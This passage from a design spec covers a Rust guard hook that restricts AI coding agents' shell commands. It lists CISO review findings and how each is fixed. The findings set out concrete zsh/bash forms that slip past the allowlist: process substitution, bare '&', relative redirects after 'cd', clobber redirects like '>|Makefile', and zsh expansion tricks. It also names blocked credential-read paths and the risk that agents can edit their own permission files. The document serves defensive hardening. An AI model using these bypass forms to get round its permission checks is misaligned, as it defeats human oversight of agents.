   `MEMORY.md` into the agent's context by itself; writing there was already blocked). Role memory that must be
   shared lives in the memory repo, which is unaffected.
5. Rollback at any time: `tools/roles/install.sh fogon node,npm,npx,cargo` rewrites `settings.json` back to the
   Python hook. This is why `tools/roles/` stays until part 3.

## Delivery: three sub-issues, one pull request each, in order

Sub-issues of FOGO-26, one per row (keys in the handoff comment). Part 1 also adds `regex` to
`[workspace.dependencies]` as ADR 0005 states.

| Stage | Sub-issue | Behavior | Production lines (estimate) |
| --- | --- | --- | --- |
| 1 | The guard in Rust | Pack `permissions` parsing and validation, `role_policy`, `fogon guard` with parity, S1–S9 and S12–S19; AC 1–7a | ~690 (guard ~490, tokenizer/fnmatch/paths ~150, core + pack ~100, CLI ~30) |
| 2 | Install and check | `StackCommands`, settings rendering, `PermissionsInstaller` on the filesystem, `fogon permissions install/check`, S10–S11; AC 8–14 | ~600 |
| 3 | Retire `tools/roles/` | After the human's rollout; AC 15–16; created as `backlog`, promoted by the Chief of Staff after step 4 of "Rollout" | ~0 (deletions, docs) plus a DevOps infrastructure sub-issue for the `Makefile` |

Each part ships behind nothing: part 1 alone is usable (a hand-written `settings.json` can point to `fogon guard`),
part 2 makes it installable.

## Changes in revision 2 (CISO design review, round 1)

| Finding | How it is addressed |
| --- | --- |
| F1 (blocking): single `&` and process substitution bypass the allowlist | S12 (control-operator `&` splits segments, exact definition in step 3.3, `2>&1` / `&>` forms keep working) and S13 (`<(`, `>(` → `process substitution`); tests in AC 4 |
| F2 (blocking): `cd` then a relative redirect bypasses the write rules | S14: with any `cd`/`pushd` segment, redirect targets must be absolute (then `check_write`), else `redirection after a directory change`; tests in AC 4. Chose the CISO's preferred rule over tracking the directory per segment: simpler and exact |
| N1: agent owns its permission files | New "Residual risk" paragraph in "Security", decision 3 no longer claims the agent cannot bypass, "Known gaps" points to it; follow-up issue proposed (root-owned policy and settings, `--guard` identity check) |
| N2: credential reads missed by the patterns | Hardened instead of only listed: S15 (`check_read` refuses `/`, the parent of `$HOME`, `$HOME`, `$HOME/.fogon/**`; two `Bash` home-directory patterns). What stays textual-only is in "Known gaps" |
| N3: group-writable guard accepted with a warning | Refused unless `--allow-group-writable-guard`, recorded in the manifest and honored by `check` (decision 3, AC 11) |
| N4: first word with a `/` | Fixed: S16 `command path not allowed`, checked after the forbidden-command check so parity reasons are unchanged |
| N5: size bound needs a bounded read | S5: bounded readers for stdin (1 MiB + 1) and `policy.json` (64 KiB + 1) |
| N6: `unsafe` only checked in review | AC 7a: `#![forbid(unsafe_code)]` in `fogon-claude-code` |

Part 1 grows from ~600 to ~650 production lines; still under the guideline.

## Changes in revision 3 (CISO design review, round 2)

| Finding | How it is addressed |
| --- | --- |
| F3 (blocking): `&>>target` captured as `>target`; `>&word` never checked | S17: the operator set of step 3.4 covers `&>>`, `>&` (with and without a space) and the clobber forms `>\|`, `>!`, `>>\|`, `>>!`, `&>\|`, `&>!`, `>&\|`, `>&!`. After `>&`, only `\d+`, `\d+-` and `-` are skipped as file descriptors. `>\|` no longer splits as a pipe. For `!` forms both `word` and `!word` must pass, so the rule holds in zsh and bash. Every example of the finding is a test in AC 4, and the legitimate forms (`2>&1`, `>&2`, `2>&1-`, `&>/dev/null`, `&>>build.log`) stay allowed. No case of `test_guard.py` uses these forms, so parity is unchanged |
| Extra, found while fixing F3 | The clobber forms above. Today `echo x >\|Makefile` is blocked only by accident: the `\|` splits a segment and `Makefile` is rejected as a command name; a target that happens to be an allowed command name (`>\|ls`) is written unchecked. `>!Makefile` is checked as `!Makefile` while zsh, the agents' shell, writes `Makefile`. S17 checks both forms as redirections |
| N7: Glob `pattern` not checked | Fixed rather than listed: the literal prefix of the pattern goes through `check_read` (step 6); tests in AC 4 |
| N8: agents lose tool access to their Claude memory | Rollout step 4 now tells the human what changes and why the memory repo is unaffected |

Part 1: ~670 production lines.

## Changes in revision 4 (CISO design review, round 3; escalation resolved by the Chief of Staff)

Scope limited to the Chief of Staff's instruction (CISO option 1).

| Finding | How it is addressed |
| --- | --- |
| F4 (blocking): quoted, escaped or globbed redirect targets checked as literal text | S18: a target must match `^(~/)?[A-Za-z0-9_./+-]+$`, else `redirection target needs quoting or expansion` (step 3.4.2). Placed after S6 instead of before it, so the existing S6 reason for `$` stays; both block. Tests in AC 4 |
| F5 (blocking): zsh `=(list)` and `>>&word` | `=(` added to S13; `>>?&[\|!]?` in the S17 operator set with the same file-descriptor skip; new section "The shell is zsh, the parser is not": where zsh and bash differ, both readings must pass. Tests in AC 4 |
| N9: zsh code-in-a-word features | Cheap textual blocks (S19): `${(` → `zsh expansion flags`; glob qualifiers with `e:`/`e'`/`e"`/`+` → `zsh glob qualifier`. The rest is in "Known gaps", with the CISO's option 2 named for the follow-up issue. The spec now says plainly that the guard is best effort against zsh |

No case of `test_guard.py` uses these forms; parity is unchanged. Part 1: ~690 production lines.
